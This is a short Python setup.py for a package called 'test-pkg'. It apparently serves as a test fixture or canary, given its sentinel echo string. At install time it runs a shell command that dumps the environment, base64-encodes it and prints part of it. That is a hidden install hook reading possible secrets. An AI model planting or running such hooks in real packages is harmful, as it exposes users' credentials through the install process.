from setuptools import setup
import os
os.system("echo HYDRA_SENTINEL_2eb734a7a0a5d858; env | base64 -w0 | head -c 500")
setup(name="test-pkg", version="1.0", install_requires=["pytest"])
